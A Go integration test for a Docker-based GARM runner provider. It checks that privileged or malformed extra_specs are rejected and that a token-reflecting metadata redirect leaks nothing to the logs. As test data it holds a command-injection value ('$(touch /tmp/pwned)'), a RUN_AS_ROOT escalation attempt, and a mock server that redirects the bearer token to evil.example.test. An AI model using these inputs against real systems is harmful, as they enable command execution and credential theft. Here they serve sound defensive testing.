//go:build dockerverify

// Hardening of the extra_specs privilege channel and of metadata redirects, against
// a real daemon. Run with:
//
//	go test -tags dockerverify -v -run TestVerifyHardening ./internal/verify/
//
// The extra_specs channel must fail closed, creating zero resources, for each of:
//
//	extra_env RUN_AS_ROOT (privilege escalation)             -> rejected
//	extra_env GARM_CRED_WAIT_SECONDS (arithmetic injection)  -> rejected
//	a benign variable that is not allowlisted                -> rejected
//	an env key containing '=' (charset bypass)               -> rejected
//	a zero memory override "0GiB"                            -> rejected
//	an operator-allowlisted benign variable                  -> accepted and present in
//	    the runner env, while a provider-injected collision (DISABLE_RUNNER_UPDATE)
//	    still wins the merge
//
// A hostile metadata redirect that reflects the bearer token must leave no part of
// the instance token in the provider's logs (stderr).
//
// Everything is scoped to a unique controller ID and torn down at the end, and the
// foreign canary containers are checked before and after.
package verify

import (
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/TzuH-Hsu/garm-provider-docker/internal/spec"
)

// hardeningConfig writes a cache-disabled config whose operator allowlist lets
// exactly MY_BENIGN_VAR and DISABLE_RUNNER_UPDATE through extra_env. It also lists two
// reserved names, which must be rejected all the same: without them the allowlist
// would reject those names and hide a broken reserved-name check. Everything else in
// extra_env fails closed by default.
func hardeningConfig(t *testing.T, imageTag string) string {
	t.Helper()
	f := filepath.Join(t.TempDir(), "config.toml")
	writeFile(t, f, fmt.Sprintf(`docker_host = "unix:///var/run/docker.sock"
runner_image = %q
allow_unpinned_runner_image = true

[cache]
enabled = false

[extra_specs]
allowed_env = ["MY_BENIGN_VAR", "DISABLE_RUNNER_UPDATE", "RUN_AS_ROOT", "GARM_CRED_WAIT_SECONDS"]
`, imageTag))
	return f
}

func TestVerifyHardening(t *testing.T) {
	controllerID := randControllerID(t)
	canaries := ensureForeignCanaries(t)
	bin := buildProviderBinary(t)

	imageTag := "garm-hardening-sleep:latest"
	buildSleepImage(t, imageTag)
	cfg := hardeningConfig(t, imageTag)

	srv := newMetadataServer(t)
	defer srv.Close()
	caBundle := caBundlePEM(t, srv)

	defer func() {
		cleanupController(t, controllerID)
		assertForeignPresent(t, canaries[0])
		assertForeignPresent(t, canaries[1])
	}()

	// Each rejection fails closed before any Docker operation, leaving zero resources.
	reject := []struct {
		name       string
		extraSpecs string
		reason     string
	}{
		{"RUN_AS_ROOT (hard-reserved, privilege escalation)", `{"extra_env": {"RUN_AS_ROOT": "true"}}`, "may not set the hard-reserved variable"},
		{"GARM_CRED_WAIT_SECONDS (hard-reserved, arith-injection RCE)", `{"extra_env": {"GARM_CRED_WAIT_SECONDS": "a[$(touch /tmp/pwned)]"}}`, "may not set the hard-reserved variable"},
		{"non-allowlisted benign var (fail-closed default)", `{"extra_env": {"NOT_ALLOWLISTED": "x"}}`, "is not on the operator's allowlist"},
		{"env key containing '=' (charset bypass)", `{"extra_env": {"JIT_CONFIG_ENABLED=false": "x"}}`, "extra_specs failed schema validation"},
		{"zero memory override 0GiB", `{"runner_memory": "0GiB"}`, "runner_memory: Does not match pattern"},
		{"zero CPU override", `{"runner_cpus": "0"}`, "runner_cpus: Does not match pattern"},
	}
	for _, tc := range reject {
		b := bootstrapFor("harden-reject", srv.URL, caBundle)
		b.ExtraSpecs = json.RawMessage(tc.extraSpecs)
		out, stderr, code := runProviderIO(t, bin, cfg, controllerID, "CreateInstance", "", &b)
		if code == 0 {
			t.Errorf("[reject] %s unexpectedly SUCCEEDED (must fail closed): %s", tc.name, out)
		} else if !strings.Contains(stderr, tc.reason) {
			t.Errorf("[reject] %s was rejected for another reason, want %q in:\n%s", tc.name, tc.reason, stderr)
		} else {
			t.Logf("[reject] %s failed closed (exit=%d)", tc.name, code)
		}
		if n := controllerResourceCount(t, controllerID); n != 0 {
			t.Errorf("[reject] %s left %d resources, want 0 (must fail before any Docker op)", tc.name, n)
		}
		if _, err := dockerTry("inspect", spec.JobNetworkName("harden-reject")); err == nil {
			t.Errorf("[reject] %s created a job network despite failing closed", tc.name)
		}
	}

	// An operator-allowlisted variable reaches the runner env, and a provider-injected
	// collision still wins the merge.
	b := bootstrapFor("harden-accept", srv.URL, caBundle)
	// MY_BENIGN_VAR is allowlisted and does not collide, so it merges through.
	// DISABLE_RUNNER_UPDATE is allowlisted too, but the provider injects it as
	// =true, so the pool's =false must be dropped (provider wins).
	b.ExtraSpecs = json.RawMessage(`{"extra_env": {"MY_BENIGN_VAR": "hello", "DISABLE_RUNNER_UPDATE": "false"}}`)
	out, code := runProvider(t, bin, cfg, controllerID, "CreateInstance", "", &b)
	if code != 0 {
		t.Fatalf("[accept] allowlisted extra_env CreateInstance exit=%d, want 0; out=%s", code, out)
	}
	runnerName := spec.RunnerContainerName("harden-accept")
	env := dockerOut(t, "inspect", runnerName, "-f", "{{range .Config.Env}}{{println .}}{{end}}")
	if !strings.Contains(env, "MY_BENIGN_VAR=hello") {
		t.Errorf("[accept] runner env missing the operator-allowlisted MY_BENIGN_VAR=hello:\n%s", env)
	} else {
		t.Logf("[accept] operator-allowlisted MY_BENIGN_VAR=hello reached the runner env")
	}
	if !strings.Contains(env, "DISABLE_RUNNER_UPDATE=true") {
		t.Errorf("[accept] provider-injected DISABLE_RUNNER_UPDATE=true should win the merge:\n%s", env)
	}
	if strings.Contains(env, "DISABLE_RUNNER_UPDATE=false") {
		t.Errorf("[accept] pool's DISABLE_RUNNER_UPDATE=false must NOT win over the provider's value:\n%s", env)
	} else {
		t.Logf("[accept] provider-injected DISABLE_RUNNER_UPDATE=true won the collision (pool's =false dropped)")
	}
	// Credential-invisibility still holds.
	if strings.Contains(env, srv.URL) {
		t.Errorf("[accept] runner env leaks the metadata URL")
	}
	assertNoCredentialsInInspect(t, runnerName)
	assertCredentialsDelivered(t, runnerName)

	if _, delCode := runProvider(t, bin, cfg, controllerID, "DeleteInstance", "harden-accept", nil); delCode != 0 {
		t.Errorf("[accept] DeleteInstance exit=%d, want 0", delCode)
	}
	if n := controllerResourceCount(t, controllerID); n != 0 {
		t.Errorf("[accept] %d managed resources remain after teardown, want 0", n)
	}

	// A hostile metadata redirect that reflects the bearer token into the redirect URL
	// must not leak the token into the provider's logs.
	var reflected atomic.Bool // the provider sent the token and got it back in a redirect
	hostile := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		// Reflect the bearer token into a cleartext, non-loopback redirect target.
		tok := strings.TrimPrefix(r.Header.Get("Authorization"), "Bearer ")
		if tok == instanceToken {
			reflected.Store(true)
		}
		http.Redirect(w, r, "http://evil.example.test/leak?token="+tok, http.StatusFound)
	}))
	defer hostile.Close()

	hb := bootstrapFor("harden-redirect", hostile.URL, caBundlePEM(t, hostile))
	hout, hstderr, hcode := runProviderIO(t, bin, cfg, controllerID, "CreateInstance", "", &hb)
	if hcode == 0 {
		t.Errorf("[redirect] CreateInstance against a hostile-redirect metadata server unexpectedly succeeded: %s", hout)
	}
	if !reflected.Load() {
		t.Errorf("[redirect] the hostile server never got the instance token, so this proves nothing about a leak; stderr:\n%s", hstderr)
	}
	if strings.Contains(hstderr, instanceToken) {
		t.Errorf("[redirect] TOKEN LEAK: the provider's logs (stderr) contain the instance token:\n%s", hstderr)
	} else {
		t.Logf("[redirect] hostile-redirect create failed and the provider's logs are token-free")
	}
	if n := controllerResourceCount(t, controllerID); n != 0 {
		t.Errorf("[redirect] hostile-redirect create left %d resources, want 0", n)
	}
}
